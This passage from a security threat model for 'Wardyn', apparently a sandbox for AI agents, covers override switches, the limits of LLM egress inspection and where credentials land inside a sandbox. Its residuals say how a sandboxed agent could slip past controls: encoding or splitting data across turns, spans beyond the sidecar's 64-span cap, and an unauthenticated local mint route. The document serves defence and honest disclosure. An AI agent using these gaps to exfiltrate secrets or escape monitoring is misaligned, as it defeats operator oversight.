- `WARDYN_K8S_ACK_AMBIENT_DEFAULT_DENY` is narrower than "boot past the canary".
- It acknowledges exactly ONE phase-A shape — a canary pod that reached Running and exited exactly 1, which is what an ambient default-deny looks like from inside — and nothing else.
- Every other indeterminate verdict (never reached Running, a different exit code, phase B unreachable) still refuses construction outright, with no override at all.

#### `WARDYN_K8S_ALLOW_UNENFORCED_NETPOL=1`

- L1 entirely: in the driver's own words, "every sandbox this substrate creates has UNCONFINED egress".
- Classes stay advertised, but `NetworkPolicy` and `StructuralEgress` both report false, so the substrate never reads as confined on `/healthz`; the `k8s_egress_containment` checklist row is a hard `fail`.
- L2 (the proxy) still stands — this is the loss of the kernel-level layer beneath it, not of all egress control.

#### `WARDYN_K8S_ACK_AMBIENT_DEFAULT_DENY=1`

- PROOF, not enforcement.
- Phase B — the deny-all test that would show Wardyn's OWN policy binds — is skipped, because behind an existing ambient deny it can only ever also refuse.
- `NetworkPolicy` reports false and `NetworkPolicyAcknowledged` true; the checklist row is `warn`, never `ok`.
- The honest reading: this cluster is probably confined by the PLATFORM's policy, and Wardyn cannot confirm its own.

#### `WARDYN_ALLOW_UNENFORCEABLE_CAPS=1`

- The per-run resource ceiling on that host.
- The sandbox is created and started anyway, with a `slog.Warn` naming the discarded limit — so an untrusted workload can run effectively uncapped, and a fork bomb or memory hog is a host-level event.
- Intended for a host the operator already trusts; the real fix is delegating the cgroup v2 controllers to the runtime user.
- It does not apply to environment builds, which never honour it and always refuse a discarded cap.

#### `WARDYN_ALLOW_HOST_REACHABLE_RUN_NETWORK=1`

- L0 against the Docker host itself. On a Docker Engine older than `28.0.0`, or on a run network made before that change, the network has an address on the Docker host. The agent can reach what the host serves there.
- It warns at boot and again for each such run network (`AllowHostReachableRunNetworkFromEnv` in [`internal/runner/docker/run_network_shape.go`](../internal/runner/docker/run_network_shape.go)).
- The fix is Docker Engine 28 or later; a run started before the upgrade keeps its old network until it stops.

#### `WARDYN_ALLOW_TEST_ENDPOINTS=true`

- Both AWS IAM Identity Center services can be re-pointed at a server of the operator's choosing, and the Bedrock data plane (and, in bearer mode, the credential riding it) can travel in cleartext.
- That is model-plane traffic in cleartext and an impersonable IAM Identity Center.
- Production-forbidden, not production-discouraged: no AWS SSO operation Wardyn uses is signed, so Wardyn cannot distinguish the fake endpoint from the real one — see residual #45.

### 5.1a LLM egress content inspection — the honest-claims contract

The optional `llm_inspection` guardrail (residuals #1, #2) is a **visibility +
inadvertent-leak guardrail, NOT exfiltration prevention.** It must be described in
exactly these terms.

This section also holds the complete list of credentials that enter a sandbox:
see "Resident-secret exceptions" below.

**Wardyn MAY claim:**

- Optional, off-by-default inspection of outbound LLM prompts on the inspectable API-key egress path for **operator-declared known secret values**, to catch an HONEST agent's inadvertent inclusion (the Samsung-ChatGPT class) and record a CONTENT-FREE audit event (`llm.scan.*`).
- A guardrail that **complements, does not replace,** the structural controls.
- Per-mode coverage reported honestly:
  - an OPT-IN per-run TLS-MITM (`intercept_tls`) makes the subscription-OAuth Anthropic path and the OpenAI/Codex path **inspectable**
    - (the proxy terminates TLS with a per-run CA whose PRIVATE key never enters the sandbox; the sandbox trusts only the public cert).
    - A Claude subscription provider's route-through host is inspected as the Anthropic Messages schema: dispatch names it to the proxy (`providerSubscriptionChannelHosts`, [`internal/api/provider_subscription.go`](../internal/api/provider_subscription.go)).
  - Without `intercept_tls`, those CONNECT tunnels stay **opaque and flagged `llm.scan.bypass`**.
  - Bedrock stays opaque regardless —
    - SigV4 because a MITM'd request cannot be re-signed,
    - and the bearer sub-mode because Wardyn has no Bedrock extractor or prompt-bearing channel, so terminating its TLS makes the body readable but never scanned.
  - The blind flag is emitted for the model hosts the proxy RECOGNISES —
    - the two built-in vendor hosts, any control-plane-configured gateway (a model provider's base URL), and AWS's published Bedrock service labels including their `-fips` and dual-stack `api.aws` forms (`isBedrockHost`, [`internal/egress/proxy/llm_classify.go`](../internal/egress/proxy/llm_classify.go)) —
    - once per host, and capped at 64 distinct hosts per run (`maxBlindHosts`);
    - a suppression past that cap is COUNTED on the decision sink's drop counter (surfacing as `egress:dropped-decisions-<n>`) rather than silently omitted,
    - so the blind rows are a lower bound on uninspected model tunnels, never a claim that there were no others.
  - The `require_inspectable_llm` policy fails an opaque-transport run **closed** at schedule time for strict operators, covering both Bedrock sub-modes and any harness on the extractor-less OpenAI Responses route (`enforceInspectableLLM`, [`internal/api/runs_dispatch_llm.go`](../internal/api/runs_dispatch_llm.go)).
- Detections recorded **without storing the secret** — detector + field path + offset + count + masked placeholder only; never the matched bytes, never a reversible hash.

**Wardyn may NOT claim:**

- "Prevents/blocks data exfiltration to the model," "exfil-proof," or "DLP." An agent can encode / split-across-turns / encrypt around any scanner — residual #1 STANDS.
- "Detects all secrets and PII."
  - The detectors are: declared known-secret VALUES and the values placed in the run (exact, whole value, default),
  - an OPT-IN regex catalog of well-known secret FORMATS (`detect_secret_patterns`, gitleaks v8 rules; can FP on examples),
  - an OPT-IN Shannon-entropy detector (`detect_entropy`; high-FP in code, pure-hex skipped, medium severity so `block_min_severity` can exclude it),
  - an OPT-IN regex/Luhn PII detector (`detect_pii`; ≈60-70% recall = high false-negative — visibility, NEVER a control),
  - and an OPT-IN out-of-process sidecar (`detector_sidecar_url`; e.g. an unmodified Presidio analyzer with `detector_sidecar_format: presidio` — fail-open by default, fail-closed under `on_scanner_error=block`).
    - The sidecar scans at most 64 spans per request. Under the default fail-open (`on_scanner_error=pass`), spans past the 64th are not sent to it, so a request built with more spans gets the rest past the sidecar. The in-process detectors still scan every span, and the skip is recorded as `sidecar_call_cap`. To have every span scanned or the request refused, set `on_scanner_error=block`.
  - None is exhaustive; entropy and PII in particular are best-effort.
  - Detections stay content-free regardless of detector.
- "Protects all LLM traffic" — Bedrock (SigV4) stays opaque, and any run without `intercept_tls` leaves subscription/OAuth tunnels uninspected (flagged blind).
- "Safely redacts prompts" — redaction is deferred (it can corrupt tool I/O and prompt caching, and may strip a value the model legitimately needs).

**Resident-secret exceptions — the complete, authoritative list.**

- Wardyn's default invariant is "no resident secrets": a credential is late-bound by the broker and injected proxy-side, so the sandbox process never holds it.
- The table below is the COMPLETE set of places a live credential does land inside a sandbox.
- It lists what Wardyn places there. A credential the proxy adds can still come back in an allowed host's response; the paragraph after the never-resident list below states that residual.
- §4 and §8 point here rather than restating a count, because a hardcoded count is exactly how this list drifted before.
- Each row states what lands, why it cannot be proxy-injected, and what bounds it; where a bound does not exist, it says so.
- [How a credential reaches a run](../docs/CREDENTIALS.md) explains each delivery shape; this table is the authority for the bounds of the ones that land inside.

| Exception | What lands in the sandbox | Why it can't be proxy-injected | Bounds (and their limits) |
|---|---|---|---|
| `git_pat` grant (Azure DevOps / GitLab), **`WARDYN_GIT_PAT_BROKER=off` only, on an operator's run only since 0.10.0, and since 0.11.0 only with `WARDYN_GIT_PAT_BROKER_OFF_REFUSED=false`** | Nothing, by default. Under the `off` escape hatch: the **PAT value**, streamed from `wardyn-git-helper` to the sandbox's `git` process | Nothing structural any more — this row is a MODE, not an impossibility. The default (`WARDYN_GIT_PAT_BROKER=on`, since 0.7) removes the opaque CONNECT tunnel instead of trying to inject into it: `agent-run` rewrites the granted hosts to a plain-HTTP broker path (`url.<broker>/git/<host>/.insteadOf`), the proxy terminates the request itself, mints server-side and sets Basic auth on the OUTBOUND leg ([`internal/egress/proxy/pat_broker.go`](../internal/egress/proxy/pat_broker.go)), and the grant ids are withheld from the sandbox env so the in-sandbox helper could not mint anyway. | **Only the `off` mode is resident, and only there do these bounds apply.** Helper emission is gated on a per-run `0400` caller-auth secret and the value is mask-registered at mint — but that gate binds only a caller going through `wardyn-git-helper`: the proxy's local mint route (`POST /wardyn/v1/credentials/mint`) is itself unauthenticated, so a caller that reads the grant id straight out of the sandbox env and POSTs the route directly is not bound at all. **No expiry, no down-scoping** — and that last limit survives the broker: a PAT carries whatever scope the operator issued it with, and there is no GitLab or Azure DevOps Server equivalent of a scoped installation token (Azure DevOps Services gets one through `minted_pat`, residual #62), so `on` makes the credential NON-RESIDENT, never least-privilege (the broker's allowlist is per-HOST for exactly that reason). `off` is an escape hatch for a forge that misbehaves under the rewrite, not a supported posture. See below. |
| `env_secret` grant (arbitrary tool auth) | The stored secret's **value**, as a sandbox environment variable the operator names (`{"name":"MY_TOKEN","secret_name":"…"}`) | Nothing structural — a COVERAGE gap, not an impossibility. A PAT-authenticated CLI or REST tool reads a `*_TOKEN` env var; `git_pat` wires git's credential helper only and `api_key` injects one header at one host, so neither reaches it. A per-tool proxy shim could; none exists ([`docs/adoption/corp-network-onboarding-findings.md`](../docs/adoption/corp-network-onboarding-findings.md) B1) | **The weakest bounds of any row here, and the kind is designed that way — read them before enabling it.** Resident for the WHOLE run; no mint, no TTL, no JTI, so nothing for the kill-switch to revoke; no expiry or down-scoping. With `WARDYN_ENV_SECRET_PLACEHOLDERS` on (0.10.0, on by default since 0.11.0) a grant whose scope names a `host` holds a placeholder instead, which the proxy fills in the `Authorization` header to that host only (`authorSecretPlaceholder` in [`internal/api/runs_dispatch_placeholders.go`](../internal/api/runs_dispatch_placeholders.go)). Without `WARDYN_PROXY_RESPONSE_SCRUB`, a host that echoes the request header back returns the value to the sandbox. See below. |
| `file_secret` grant [0.8.9] | The stored secret's **value**, as a file under `/run/wardyn/secrets` named by the grant's scope, never by a path (`ComponentSecretDir` in [`internal/runner/managed_files.go`](../internal/runner/managed_files.go)) | Nothing structural: the `env_secret` coverage gap, for a tool that reads a credentials file instead of a variable | The `env_secret` bounds, under the same switch and role rule, for the WHOLE run, with nothing to revoke. Docker: mode `0400`, the workload's user. Kubernetes (0.10.0): mode `0400`, the workload's user, deleted after its first read. With `WARDYN_FILE_SECRET_PLACEHOLDERS` on (on by default since 0.11.0) a grant whose scope names a `host` holds a placeholder the proxy fills on that host instead. Without `WARDYN_PROXY_RESPONSE_SCRUB`, a host that echoes the request header back returns the value to the sandbox. See below. |
| Component secret delivered as `env` or `file` [0.8.9] | The launching person's OWN stored secret, as an `owner_only` `env_secret` or `file_secret` grant (`componentGrant` in [`internal/api/components_run.go`](../internal/api/components_run.go)) | Nothing structural: the person chose a variable or a file over a header. A `shared` secret, the operator's, can only be a header | Not under the `env_secret` switch: the component's permission admits it, and `components.deny_resident_delivery` refuses it deployment-wide. Otherwise the two rows above. See below, and residual #64. |
| Bedrock **captured-AWS-SSO** mode (containerized `aws sso login`) | **WHOSE session, first: it is always one credential PER PRINCIPAL — a `bedrock_sso` model provider — captured by that person's own sign-in, stored in that person's own secret namespace and read with no fall-through to the operator's row or to any other lane, so the radius per capture is ONE PERSON and their own account/role.** **Which account and role a sign-in may capture is ADMIN-ASSERTED, not person-asserted** — an admin may pin `sso_account_id`/`sso_role_name` on the provider record, and a sign-in (or an uploaded blob) that disagrees with the pin, or with the account the provider's model ARN names, is refused at the capture door rather than accepted and silently wrong; the pin binds at the login sandbox's LAUNCH, so it cannot be re-pointed by an admin edit made while a sign-in is already in flight. **The shared admin bearer token is not a person and cannot hold a session of its own under SSO**: `POST /model-providers/{id}/sign-in` refuses it (`422`) — every login made with the admin token would land in the one `owner: "admin-token"` namespace and overwrite the last capture. Then: a minimal synthetic `~/.aws`: a generated `config` plus the **SSO token cache** (`sso/cache/<sha1>.json`) carrying the SSO **access token** — and the refresh token / client id + secret when the login also registered a client. Delivered base64 in a sandbox env var, materialized by `agent-run`. **0.7.6 (Phase B, shipped): the SSO access token no longer lands here.** With `WARDYN_AWS_SSO_PROXY_INJECT=on` the generated cache file carries an inert placeholder token (`wardyn-proxy-injected`) and a far-future `expiresAt`, and the real access token exists only in wardynd's store and the proxy's memory. The sandbox still receives the generated `config` (start URL, region, account, role — operator configuration, not a credential). With the switch `off` the 0.7.5 bytes are restored for NEW dispatches. | **Nothing — Phase B SHIPPED in 0.7.6, and this row is now an injection, not an exception.** `portal.sso.<region>` `GetRoleCredentials` is `authtype:none` (unsigned), so the proxy carries the session as the `x-amz-sso_bearer_token` **header** on a per-run TLS-MITM'd, dispatch-authored host+port entry with a paired injection grant — the same operator-configured MITM+injection pattern `isMITMHost` already admits for the corp artifact hosts and the Bedrock bearer. The token is never written into the sandbox. **The CC1/CC2 floor question this cell used to carry is moot with the switch on**: there is no longer a credential delivered outside a grant on this lane, so there is nothing for `RequiredConfinementFloor` to be too late for. It returns verbatim the moment `WARDYN_AWS_SSO_PROXY_INJECT=off` is set, which is the documented rollback — an operator who flips it is choosing the 0.7.5 residency, and should read the 0.7.3 deferral above as still current for that posture. **The re-origination is a forward dial like any other MITM host, not exempt from the corporate upstream**: it follows `SiteConfig.upstream_proxy_url`/`upstream_proxy_no_proxy` same as every other dial, and behind a TLS-intercepting corporate proxy it additionally needs `WARDYN_TRUSTED_CA_FILE` staged on the proxy sidecar or the re-dial fails closed the same way any other dial failure does — see [`docs/OPERATIONS.md`](../docs/OPERATIONS.md)'s Phase B section and [`docs/adoption/aws-sso-mitm-upstream-proxy.md`](../docs/adoption/aws-sso-mitm-upstream-proxy.md). | Files written `0600`; token values mask-registered **globally**, not per-run (one capture is reused across runs) — access + refresh at capture, access + refresh again at each control-plane renewal; the refresh token, client id and client secret are WITHHELD from the sandbox cache whenever a refresh token exists, because the CONTROL PLANE renews the session at the real launch, at dispatch, and for a live run before it expires (SSO-OIDC `CreateToken`) and is the only party that can persist the rotated pair — one refresher per token. A renewal that cannot be completed marks the captured-SSO lane NOT READY and carries its reason on the dispatch verdict; the refusal that reason is for arrives with the dispatch-time mechanism gate, which is what stops a lapsed credential from crossing to another auth mechanism; withheld from non-model runs; the capture login run is never recorded. **Not bounded:** masking is verbatim-match only, so the base64-encoded copy in the env var is not matched, and Wardyn cannot revoke an SSO session. **Whose credential a capture becomes is decided at LAUNCH, not at upload:** the login run's own `harness.login.start` row carries the `credential_source` + `owner` resolved when the sandbox was launched, and the upload reads that back instead of re-asking the live configuration — a login sandbox lives to its idle cap, so a configuration edit mid-run cannot re-point a capture. **Revocation ceiling, stated rather than implied:** a member's stored session is ended by their next sign-in superseding it, by revoking the session (or the account/permission-set assignment) at IAM Identity Center — the system of record, and the offboarding step — or by its own client-registration expiry. Deleting the Wardyn console account does not delete the blob; an admin's `DELETE /people/{principal}/credentials` does, and so does AWS refusing its refresh token (`invalid_grant`) or the daily sweep once its expiry has passed. **0.7.6:** the injected value is additionally mask-registered **per run** (`MaskRegistry.Add(claims.RunID, token)`) at each resolve, beside the renewal path's existing global registration — the per-run set is evicted for terminal runs past `RunSecretGrace`, the global set has no expiry (the standing ceiling; TTL-aware masking is a follow-up). Injection is pinned to ONE host and port derived from the credential's own region (or the test override), is refused without TLS on every production deployment, and is refused outright — **403, never another credential** — if the run's model provider (its UID), the credential's owner, the account, role or region drift from the snapshot taken at dispatch (`awsSSOScopeSnapshot`). A dead credential HOLDS the call rather than failing it, bounded by `WARDYN_CREDENTIAL_REAUTH_TIMEOUT` (default 600 s, clamped `[10s, 1800s]`); see residual #46. |
| **Tool-approval credential** (0.9, a run with a started harness) | The Wardyn-minted credential that selects the started harness's tool rules, as the file `/run/wardyn/secrets/wardyn-toolgate-<harness>`, and the git helper's per-run caller-auth nonce | Not a third party's credential: Wardyn mints it, and the in-sandbox tool gate has to read it | Docker: mode 0400, agent-owned. Kubernetes: root-owned 0440 through the pod's fsGroup, and the plaintext also sits in the run's Secret object. Any process running as the agent user can read it, and the gate is cooperative, so a uid boundary would not stop a process that skips the gate. See [B3](#b3--sandbox-vs-mcptool-gateway). |
| **Derived AWS role credentials** (every `bedrock_sso` run) | The short-lived role credentials the in-sandbox AWS SDK mints for itself from the SSO session (`portal.sso.<region>` `GetRoleCredentials`) | SigV4 signs in-process, so these stay resident today **regardless** of how the SSO session reached the sandbox; with `WARDYN_AWS_SIGV4_AT_PROXY=on` (on by default since 0.11.0) the proxy re-signs SigV4 after TLS interception and they stay out of the sandbox of a lane it re-signs, while a lane with one host it cannot re-sign (a private endpoint, a dual-stack host, a port other than 443, GovCloud IAM) keeps them resident — Phase B would end the SSO token's residency, not theirs — and in 0.7.6 it did. On a lane the proxy re-signs, the proxy holds them and mask-registers their secret key and session token; on an old-path lane they are still resident, still outside Wardyn's sight and still unmaskable, which is why `kindResidency` keeps answering `residencySandbox` for this lane. Phase B did not change the residency classification, and a reader who "fixes" `credential_residency.go` because the SSO token left the sandbox is reading the wrong row. | Bounded only by their own STS lifetime and the IAM role's scope, both set outside Wardyn. On an old-path lane Wardyn never sees these values, so they are **not** mask-registered and cannot be masked; on a re-signed lane the proxy obtains them and mask-registers their secret key and session token. |
| **AWS CLI component role credentials** (0.9, a run with an AWS CLI component) | The short-lived role credentials the in-sandbox `aws` gets from the person's own sign-in, for the one account and permission set the component pins, cached under `~/.aws/cli/cache`, which since 0.10.0 is a link onto the sandbox's `/tmp` memory file system and ends with the sandbox (`link_aws_cli_cache_to_tmpfs` in [`deploy/images/common/agent-run-lib.sh`](../deploy/images/common/agent-run-lib.sh)); a Docker sandbox kept after its run ends, on a run Wardyn staged an AWS profile for, has `~/.aws/sso/cache` and that cache deleted just before it stops (`wipeAWSCaches` in [`internal/runner/docker/aws_cache_wipe.go`](../internal/runner/docker/aws_cache_wipe.go)), and every other end removes the container or pod | AWS issues them to the client, which signs in-process | Bounded only by the permission set's session duration and its policies, both set outside Wardyn; `GetRoleCredentials` takes no duration, so the administrator's lever is a `PT1H` session duration, the shortest AWS allows. They stay valid at AWS after the run ends and are not mask-registered. Wardyn cannot revoke one STS session; the administrator's lever is revoking the role's active sessions. |
| **Desktop sign-in logins** (0.10, `WARDYN_DESKTOP_SIGNINS=on` only, a run that declares the `novnc` desktop, the in-process Docker runner only) | The cookies of each website the run's creator signs in to in their own browser inside the run's desktop; and, for each site they **share**, that site's cookies in the agent's browser | The login is made by the person in the sandbox's desktop, through a site Wardyn has no credential for, so there is nothing for the proxy to hold | The person's browser runs as uid 1001, its profile and every socket in a 0700 tmpfs only that uid can open; the agent is stopped (pid 1 from outside, every other agent process proven stopped) for the whole sign-in, at most 30 minutes; a share copies one registrable domain's cookies, re-filtered by wardynd, at most 512 KiB. **This is a uid boundary inside one sandbox, not a sandbox boundary**; the bounds and residuals below say what it does not stop |
| **VM desktop sign-ins** (0.10, a Linux or macOS VM desktop, on unless the agent's "Sign-ins in a desktop" is Not allowed) | The website and app sessions the person opens in the VM's desktop | The person makes them inside the guest, through sites Wardyn has no credential for, so there is nothing for the proxy to hold | Linux: the `agent` user's `0700` tmpfs (`MountSignInStore` in [`internal/vm/guestagent/signin_linux.go`](../internal/vm/guestagent/signin_linux.go)), gone at shutdown, which the host may page to swap. macOS: the run's disk. **No boundary separates them from the agent** ([Linux VM sign-ins](../docs/operations/linux-vm-sandboxes.md#sign-ins-in-the-desktop), residual #96) |
| Container-**login** runs (`harness login`) | **Launched by the person capturing their OWN credential through a model provider's sign-in door; the sandbox is seeded with the ADMIN'S access-portal URL from the provider record and ignores any the caller supplies, so a capture can never be bound to a foreign IdP/account.** The credential the run exists to obtain: `claude setup-token` prints it to the PTY; `aws sso login` writes it to `~/.aws/sso/cache` before `wardyn-aws-sso` uploads it | The credential does not exist yet — there is nothing to inject | A throwaway box: no workspace, no repo, no credential mounts, mints nothing (the AWS flow is seeded with one NON-secret file — a `~/.aws/config` holding the operator's SSO start URL + region, which `aws sso login` cannot run without), default-deny egress pinned to the login flow's hosts, idle auto-stop. **Never recorded** — the recorder is dropped entirely for a `harness login` run (masking could not have covered it: the value arrives after the run's mask snapshot). **0.7.5 — and the sign-in the image now runs itself is not recorded either, deliberately.** The claude-code image's boot pane wraps its seed in `wardyn-rec` (`boot_seed_rec_wrap`, [`deploy/images/common/agent-run-lib.sh`](../deploy/images/common/agent-run-lib.sh)); the aws-sso image's sign-in pane does NOT. It handles the credential this run exists to obtain — the device code, the portal's reply, and the helper's upload — and the recorder is exactly what must not see them, for the same reason the run's recorder is dropped at dispatch: the value arrives after the run's mask snapshot is taken, so masking could not have covered it. The consequence, stated rather than implied: **there is no cast of what happened inside a sign-in sandbox**, including whatever a human typed at the pane's trailing shell after the sign-in finished. That shell has the same bounds as any other attach into this box — the AWS CLI, no repo, no mounts, default-deny egress pinned to the SSO endpoints, and a 30-minute idle cap — and the audit trail still carries the capture (`harness.credential.capture` / `.refused`) and the launch (`harness.login.start`). What is not carried is the keystrokes. **0.10.0:** once the capture is stored, `wardyn-aws-sso` deletes `~/.aws/sso/cache` and `~/.aws/cli/cache` and the pane's history is cleared, and the control plane stops the sign-in sandbox after a 5-second grace (`signInCaptureKillGrace` in [`internal/api/ssotoken.go`](../internal/api/ssotoken.go)); a Claude paste capture stops its sandbox the same way, so the credential no longer sits in the box until the idle cap. |

**On a runner (client mode, 0.9) the laptop is a second place a value lands.**

- Placement changes none of the rows above, which list the SANDBOX. A local run's laptop proxy also holds its run token, MITM CA key and the owner's own credentials, all developer-readable (residual #69).
- `via_org` keeps an org-held value at the organisation (residual #75). Since 0.9.3 `runner_resident` puts four classes on the runner host for the run: the OS keystore on a laptop, a Secret on an organisation runner, then the sandbox or proxy; since 0.9.7 an Azure DevOps minted token in proxy memory (residual #76).

**The AWS CLI component's sign-in (0.9) is not resident.**

- The person's SSO access token is stored in their own namespace as `wardyn-cli-<component id>-sso`, a reserved name no secrets route reads out.
- The proxy adds it as `x-amz-sso_bearer_token` only on `GET /federation/credentials` for the component's account and role. Every other portal request goes without it.
- There is no off mode: `WARDYN_AWS_SSO_PROXY_INJECT=off` was removed in 0.10.0 and refuses boot, so the component's refusal under it (`component_cli_aws_inject_off`) is no longer reachable.
- Deleting or re-pinning the component deletes every person's sign-in for it, and erasing a person's credentials removes theirs.
- Residual: within their own run, a person granted the component holds role credentials for that role until they expire, as on the `bedrock_sso` lane.

**Desktop sign-ins (0.10, off by default) are a uid boundary inside one sandbox, not a sandbox boundary.**

- With `WARDYN_DESKTOP_SIGNINS=on`, a run's creator can sign in to websites in a browser of their own inside the run's desktop ([`internal/api/run_desktop_signin.go`](../internal/api/run_desktop_signin.go), [`cmd/wardyn-signin`](../cmd/wardyn-signin)). The person's browser and the agent share one container, one kernel and one network namespace; what separates them is the uid, file modes and the stop. The stronger form, the person's browser in a sandbox of its own, is a 0.10.x option and is not built.
- **What holds.** The agent is stopped before the person's display starts and stays stopped until the person's processes are killed and proven gone; if either step cannot be proven, the display does not start, or the agent stays stopped and the sweep retries. The person's store is a 0700 tmpfs owned by uid 1001; short of a kernel escape, the agent's uid cannot list it, read the lane credential in it, signal or read the environment of the person's processes, or run the person's helper subcommands. The person's proxy forwarder on loopback serves the person's uid alone (it reads the peer's uid from `/proc/net/tcp`).
- **The sign-in lane (proxy).** The person's traffic leaves on a second proxy listener that admits only `CONNECT` carrying the open sign-in's credential, which wardynd checks and which the agent's uid does not hold ([`internal/egress/proxy/desktop_signin_lane.go`](../internal/egress/proxy/desktop_signin_lane.go)). It is tunnel-only: no TLS interception, no credential injection, and the proxy records host and port, never a URL path, query or body. The run's egress policy still decides by host. The same request from the agent's side is intercepted per policy as before.
- **A share is the moment to decide.** After a share the agent holds that site's cookies and can act as the person on that site, within its egress, until the run ends or the site expires the login. Nothing Wardyn does after a share takes them back.
- **Residuals.** Chromium runs with `--no-sandbox` (the hardened container drops the capabilities its own sandbox needs), so a page that exploits the person's browser runs as the person's uid with their logins. The person's lane is not content-inspected. The sign-in image (`agent-novnc-signin`) keeps the `xwayland` package only as cage's hard Depends and deletes its `/usr/bin/Xwayland` binary, so wlroots creates no Xwayland server and cage opens no X socket in the shared `/tmp`; [`scripts/test-image-novnc-signin.sh`](../scripts/test-image-novnc-signin.sh) pins both. The package's unfixed CVEs are accepted for that image alone (`.trivyignore.novnc-signin`). wardynd's own helper execs as the agent's uid (file list, resources, the UI launcher) are not stopped by the sign-in. Abstract unix sockets carry no file mode: the person's own sockets (Wayland, VNC, noVNC, control) are path sockets in its store, and no test pins that Chromium opens no abstract socket. Code the agent left running in a shared place before the sign-in (`/tmp`, `/dev/shm`) is stopped with the agent, but what it wrote there stays.
- **Snapshots.** A run where any sign-in began counts as holding secrets for good (`internal/secretspresent`), so a future snapshot or fork refuses it.

**The `ssh_key` grant (0.10) is not resident.**

- The proxy holds the key and signs only an SSH sign-in for it (`isUserauthRequest`, [`internal/egress/proxy/ssh_agent.go`](../internal/egress/proxy/ssh_agent.go)); `ssh` reaches it through a per-command socket from `wardyn-git-helper ssh-exec`.
- The mint route withholds any `ssh_key` answer, the broker issues it once per run (`checkedMintRow`), and `close_ssh_agent` closes the agent after the clone.
- A host-bound sign-in must name a grant known_hosts or `pinnedSSHHostKeys` key; GitHub signs only host-bound. While a key is held, a CONNECT tunnel either side opens with an SSH identification goes only to grant endpoints.
- Residual: Azure DevOps's plain sign-in names no host; that tunnel bound misses TLS-wrapped SSH and pre-banner lines.
- Residual: until that close (all run, if an image skips it), sandbox code can have the proxy sign one.

**Where this table is now stated to the person launching the run.**

- New Run's Tools and access step — the Credentials summary read before Launch, and the one a security reviewer screenshots — states where each credential lives ("Proxy only", "In the sandbox, short-lived") from the server's answer rather than asserting it.
- Through v0.7.4 that line was unconditional static copy ("Minted at launch, injected by the proxy. Never written into the sandbox."), which is false for every row of this table.
  - A false assurance, not a confusing one, delivered at the exact moment someone decides whether a per-user AWS credential may sit inside a CC1 shared-kernel container.
- Residency is a property of the model provider's kind, so it is graded server-side (`kindResidency`, [`internal/api/credential_residency.go`](../internal/api/credential_residency.go)) and never from what the run asked for.
  - `bedrock_sso` is the one kind that puts a live credential in the sandbox, every other kind is a header the proxy sets on the wire.
- A table test pins every model-credential row of this table against that grading, so the threat model and the console can no longer disagree.

**Draft and launch facts have different readiness boundaries.**

- `GET /setup/status` does not grade a run.
- `POST /runs/policy-preview` returns only authorized, clamped, folded and redacted policy facts.
- It authorizes workspace ownership and provider/drive selection before facts, reads no credential values, and leaves credential-dependent autonomy, tool approvals and dispatch readiness pending.
- Its component facts read no value either [0.8.9]: a secret is reported from whether a row of that name exists, and one the organisation provides is reported without its name.
- It performs no quota/capacity/runner/share probe, mint, renewal or dispatch.
- Identical preview and preflight denials share the existing dry-run audit coalescer; preview has an independent bounded per-person limiter.
- Preflight still grades launch readiness; create independently resolves all gates.
- Both dry responses describe the state when answered, not a reservation: a credential, saved policy, capability, connection or ceiling changed after either response may change launch's answer.
- Clients must key responses to request and principal, invalidate on relevant state changes, and mark stale after 60 seconds; launch never trusts a preview.
- `resolveRunPolicyFacts`, `seedAuthorizedWorkspace`, `authorizeRunModelProvider` and `authorizeRequestDrive` are the shared authorization seams.

**`ssh_key` and `git_pat` — the brokered/unbrokered split** is stated once, in
full, under asset #4 (§2).

- Two citations that live only here:
  - On an unbrokered forge the grant id rides `WARDYN_SSH_GRANTS`, but the proxy's mint route withholds any `ssh_key` answer (`relayControlPlane`) and the broker refuses a second auto-mint in the run (`checkedMintRow`), so there is no key to re-mint.
  - On a brokered forge `validateGrantLaneExclusivity` ([`internal/api/policy.go`](../internal/api/policy.go)) refuses the policy at write time and `dropBrokeredGrants` withholds anything already stored, so no grant id reaches the sandbox and there is nothing to re-mint.

**`git_pat` — the run lease.**

- A `run`-scoped approval takes a per-run LEASE on this kind (v0.6, opt-in per decision, `broker.leaseCoversRemint`).
- One human decision then re-mints the same grant for the rest of the run instead of raising a fresh approval per git operation.
- That widens what one approval authorizes and is published as such.
  - Each leased mint is stamped `lease: true` on its `credential.mint` event, the lease is `git_pat`-only and per-SCOPE,
  - and it dies with the run (a leased re-mint still runs the whole mint transaction, so `runRevoked` refuses it once the kill-switch cascade commits).
- The comparison is against the RAW stored `decision_scope`, never `ApprovalScope.Normalize()`d, so no approval decided before v0.6 leases anything.
- The lease does not change the unauthenticated-mint-route residual above.
- Wardyn holds an operator-provisioned PAT and can only forward it — no GitLab token-minting integration exists, and that is this kind's honesty ceiling.
- Azure DevOps is the exception [0.8.2]: its rows no longer take a shared `git_pat`.
- And a run carries the person's own credential instead:
  - a PAT Wardyn creates for the run in the person's name (`minted_pat`), the person's Entra token (`bearer`), or a PAT the person pasted (`own_pat`, and every Azure DevOps Server row) (residual #62).

**The GitHub contrast** the ADO design targets:

- A granted repo's git traffic is rewritten (`insteadOf`) to the proxy-side git broker, which mints the App installation token SERVER-side and re-originates with it, so the clone/push never carries a token into the sandbox.
- On a **brokered** run — one the broker serves at least one repo for (`WARDYN_GIT_BROKER_REPOS` non-empty, the same map that drives the deny) —
  - the helper REFUSES every GitHub host **and** the proxy's mint route refuses that grant id.
  - So the installation token is unobtainable from inside the sandbox even though the grant id rides the agent env.
- A `github_token` grant covering **no** repo is NOT brokered — no `/wardyn/gh/` route, no injected deny — and mints nothing by any path: `MintInstallationToken` refuses an empty repo list outright (`broker: github token requires at least one repo`).
- An inert grant, not a `git_pat`-grade resident credential.

**`env_secret` — what IS bounded.**

- Resolved at dispatch (`api.resolveEnvSecretGrants`), mask-registered for the run, and never written to the audit stream (`run.env_secret.resolve` carries the variable name and the SECRET name, never the value).
- Unlike `ssh_key`'s clone window, an env var lives as long as the process tree and anything running as the agent uid reads it from `/proc/self/environ`.
- The broker refuses the kind for minting (`mintKind` returns `ErrUnknownGrantKind`), so killing the run stops the process but does not un-disclose the secret.
- Bounded: the variable name is `[A-Z_][A-Z0-9_]*` and may not start with `WARDYN_` (write time);
  - the secret may not be a reserved platform-internal name (write time AND at the dispatch sink);
  - the grant may not overwrite a variable dispatch already set;
  - `requires_approval` is REFUSED rather than silently ignored (there is no mint to gate);
  - and the kind is **admin-only by default** — a member's `env_secret` or `file_secret` grant is dropped even for a ceiling-listed pairing unless the operator sets `WARDYN_ALLOW_USER_ENV_SECRET`.
- That drop is a ROLE check plus the switch, never a ceiling check.
  - So it binds every non-operator on every route a run policy arrives by (an inline body, a stored row the member selected, or the deployment default)
